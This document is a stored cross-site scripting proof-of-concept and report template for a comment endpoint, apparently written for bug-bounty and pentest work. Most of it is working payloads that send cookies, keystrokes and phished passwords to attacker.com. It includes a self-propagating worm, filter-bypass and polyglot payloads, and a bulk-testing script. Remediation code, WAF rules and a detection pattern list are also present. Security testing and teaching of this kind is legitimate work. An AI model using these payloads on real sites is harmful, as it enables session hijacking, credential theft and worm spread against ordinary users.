# Stored/Persistent XSS PoC Template

## Vulnerability Overview

**Vulnerability Type:** Stored Cross-Site Scripting (Persistent XSS)  
**Severity:** Critical  
**CVSS 3.1 Score:** 9.0 (Critical)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:H  
**CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)  

## Description

Stored XSS occurs when user-supplied data is stored on the server (database, file system, logs) and later displayed to users without proper sanitization. Unlike reflected XSS, the malicious payload is permanently stored and affects all users who view the compromised content.

## Vulnerability Discovery

**Affected Endpoint:**
```
POST https://target.com/api/comments
```

**Vulnerable Parameter:** `comment` (POST body parameter)

**Storage Location:** Database (comments table)

**Display Location:** `https://target.com/posts/123#comments`

## Proof of Concept

### Basic Payload

```json
POST /api/comments HTTP/1.1
Host: target.com
Content-Type: application/json

{
  "post_id": 123,
  "comment": "<script>alert('Stored XSS')</script>"
}
```

### Advanced Exploitation Scenarios

#### 1. Persistent Cookie Stealer

```html
<script>
(function() {
  var exfil = new Image();
  exfil.src = 'https://attacker.com/steal?' + 
    'cookie=' + encodeURIComponent(document.cookie) +
    '&url=' + encodeURIComponent(window.location.href) +
    '&referrer=' + encodeURIComponent(document.referrer);
})();
</script>
```

#### 2. Admin Session Hijacking

```html
<script>
if (document.cookie.includes('admin_session')) {
  fetch('https://attacker.com/admin-steal', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({
      session: document.cookie,
      user: document.querySelector('.username').textContent,
      timestamp: new Date().toISOString()
    })
  });
}
</script>
```

#### 3. Persistent Keylogger

```html
<script>
var keys = [];
document.addEventListener('keypress', function(e) {
  keys.push(e.key);
  if (keys.length > 50) {
    navigator.sendBeacon('https://attacker.com/log', JSON.stringify(keys));
    keys = [];
  }
});
</script>
```

#### 4. Self-Propagating Worm

```html
<script>
// XSS worm that reposts itself to all visible comment sections
fetch('/api/posts')
  .then(r => r.json())
  .then(posts => {
    posts.forEach(post => {
      fetch('/api/comments', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
          post_id: post.id,
          comment: document.querySelector('script').outerHTML
        })
      });
    });
  });
</script>
```

#### 5. Credential Harvesting

```html
<script>
// Inject fake login form overlay
var overlay = document.createElement('div');
overlay.innerHTML = `
  <div style="position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.8);z-index:9999;">
    <div style="position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);background:white;padding:30px;border-radius:5px;">
      <h2>Session Expired</h2>
      <p>Please login again to continue</p>
      <form id="phish">
        <input type="text" placeholder="Username" id="user"><br>
        <input type="password" placeholder="Password" id="pass"><br>
        <button type="submit">Login</button>
      </form>
    </div>
  </div>
`;
document.body.appendChild(overlay);
document.getElementById('phish').onsubmit = function(e) {
  e.preventDefault();
  fetch('https://attacker.com/creds', {
    method: 'POST',
    body: JSON.stringify({
      user: document.getElementById('user').value,
      pass: document.getElementById('pass').value
    })
  }).then(() => location.reload());
};
</script>
```

## Step-by-Step Exploitation

### Phase 1: Discovery

1. **Identify Input Fields**
   ```bash
   # Map all user-controllable inputs
   - Comment sections
   - Profile fields (bio, name, location)
   - Forum posts
   - Review submissions
   - File upload metadata
   ```

2. **Test for Storage and Reflection**
   ```javascript
   // Submit unique identifier
   POST /api/comments
   {
     "comment": "UNIQUE_TEST_12345_XSS"
   }
   
   // Check if stored and displayed
   GET /posts/123
   // Search response for UNIQUE_TEST_12345_XSS
   ```

3. **Determine Context**
   ```bash
   # Submit context probe
   {
     "comment": "TEST\"'<>TEST"
   }
   # Analyze how special characters are handled
   ```

### Phase 2: Exploitation

4. **Test Basic XSS**
   ```json
   {
     "comment": "<script>alert(document.domain)</script>"
   }
   ```

5. **Bypass Filters**
   ```json
   // If <script> is blocked, try:
   {
     "comment": "<img src=x onerror=alert(1)>"
   }
   
   // If keywords are filtered:
   {
     "comment": "<svg/onload=eval(atob('YWxlcnQoMSk='))>"
   }
   
   // If HTML tags are stripped:
   {
     "comment": "javascript:alert(1)"
   }
   ```

6. **Deploy Persistent Payload**
   ```json
   {
     "comment": "<img src=x onerror=\"fetch('https://attacker.com/collect?c='+document.cookie)\" style=\"display:none\">"
   }
   ```

### Phase 3: Impact Demonstration

7. **Verify Persistence**
   - Access page in incognito mode
   - Confirm payload executes for unauthenticated users
   - Test across different user accounts

8. **Document Scope**
   - Count affected users
   - Identify admin/privileged accounts at risk
   - Map all pages displaying the payload

## Impact Assessment

**Confidentiality:** Critical - All users viewing the page are compromised  
**Integrity:** Critical - Attacker can modify content for all viewers  
**Availability:** Medium - Can cause denial of service through resource exhaustion

**Attack Scenarios:**
- Mass session hijacking affecting all users
- Privilege escalation via admin account compromise
- Self-propagating XSS worms
- Persistent phishing campaigns
- Malware distribution to all visitors
- Mass defacement

**Severity Multipliers:**
- ✅ Affects admin/privileged accounts: +2 severity
- ✅ Self-propagating capability: +1 severity
- ✅ Visible to all users: +1 severity
- ✅ No authentication required to trigger: +1 severity

## Remediation

### Immediate Actions

1. **Remove Malicious Content**
   ```sql
   -- Identify and clean infected records
   SELECT id, comment FROM comments WHERE comment LIKE '%<script%';
   UPDATE comments SET comment = '' WHERE comment LIKE '%<script%';
   ```

2. **Deploy Emergency WAF Rules**
   ```nginx
   # Block common XSS patterns
   if ($request_body ~* "(<script|javascript:|onerror=|onload=)") {
     return 403;
   }
   ```

### Permanent Fixes

1. **Output Encoding (Critical)**
   ```python
   # Python/Django
   from django.utils.html import escape
   
   def display_comment(comment):
       return escape(comment)
   ```
   
   ```javascript
   // Node.js
   const createDOMPurify = require('dompurify');
   const { JSDOM } = require('jsdom');
   const window = new JSDOM('').window;
   const DOMPurify = createDOMPurify(window);
   
   app.get('/comments', (req, res) => {
     const clean = DOMPurify.sanitize(comment);
     res.send(clean);
   });
   ```

2. **Input Validation and Sanitization**
   ```javascript
   const validator = require('validator');
   
   function sanitizeComment(comment) {
     // Remove HTML tags
     comment = validator.stripLow(comment);
     // Escape special characters
     comment = validator.escape(comment);
     // Limit length
     comment = comment.substring(0, 1000);
     return comment;
   }
   ```

3. **Content Security Policy**
   ```http
   Content-Security-Policy: 
     default-src 'self'; 
     script-src 'self' 'nonce-{RANDOM}'; 
     object-src 'none';
     base-uri 'self';
     require-trusted-types-for 'script';
   ```

4. **Database Schema Updates**
   ```sql
   -- Add content_type column to track untrusted content
   ALTER TABLE comments ADD COLUMN content_type VARCHAR(20) DEFAULT 'text/plain';
   
   -- Add sanitized_at timestamp
   ALTER TABLE comments ADD COLUMN sanitized_at TIMESTAMP;
   ```

## Testing Tools

```bash
# Automated stored XSS detection
python3 xsstrike.py -u "https://target.com/comments" --data "comment=test" --stored

# Burp Suite Collaborator
# Use Burp's stored XSS scanner with Collaborator for out-of-band detection

# Custom Python script for bulk testing
cat > test_stored_xss.py << 'EOF'
import requests

payloads = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>"
]

for payload in payloads:
    r = requests.post('https://target.com/api/comments', 
        json={'comment': payload})
    print(f"Payload: {payload}, Status: {r.status_code}")
EOF
```

## Detection and Monitoring

```python
# Server-side detection script
import re

def detect_xss_attempt(user_input):
    """Detect potential XSS payloads"""
    xss_patterns = [
        r'<script[^>]*>.*?</script>',
        r'javascript:',
        r'on\w+\s*=',
        r'<iframe',
        r'<object',
        r'<embed'
    ]
    
    for pattern in xss_patterns:
        if re.search(pattern, user_input, re.IGNORECASE):
            # Log security event
            log_security_event('XSS_ATTEMPT', user_input)
            return True
    return False
```

## References

- **OWASP Stored XSS:** https://owasp.org/www-community/attacks/xss/#stored-xss-attacks
- **CWE-79:** https://cwe.mitre.org/data/definitions/79.html
- **OWASP XSS Prevention:** https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- **DOMPurify:** https://github.com/cure53/DOMPurify

## Report Template

```markdown
**Title:** Stored XSS in [Feature] Allowing Account Takeover

**Severity:** Critical (CVSS 9.0)

**Description:**
The application stores user input in [location] without proper sanitization. 
When other users view [page], the malicious JavaScript executes in their 
browser context, enabling session hijacking and account takeover.

**Steps to Reproduce:**
1. Login to application
2. Navigate to [feature]
3. Submit payload: <script>alert(document.domain)</script>
4. As different user, visit [page]
5. Observe JavaScript execution

**Impact:**
- All users viewing the page are compromised
- Session cookies can be stolen
- Admin accounts can be hijacked
- Self-propagating XSS worm possible

**Proof of Concept:**
1. Submit comment with payload:
   POST /api/comments
   {"comment": "<img src=x onerror='fetch(\"https://attacker.com?c=\"+document.cookie)'>"}

2. All users viewing /posts/123 have cookies exfiltrated

**Affected Users:** [Number of users who viewed the page]

**Remediation:**
1. Immediate: Delete malicious content from database
2. Implement HTML output encoding
3. Deploy Content-Security-Policy headers
4. Add input validation and sanitization
```

## Advanced Payloads

```javascript
// Polyglot payload (works in multiple contexts)
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onerror=alert('XSS') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert('XSS')//>\x3e

// CSP bypass via JSONP endpoint
<script src="https://target.com/jsonp?callback=alert(document.domain)"></script>

// Mutation XSS (mXSS)
<noscript><p title="</noscript><img src=x onerror=alert(1)>">

// DOM clobbering
<form name=document><input name=cookie value='stolen'></form>

// Prototype pollution + XSS
<script>Object.prototype.污染='<img src=x onerror=alert(1)>'</script>
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
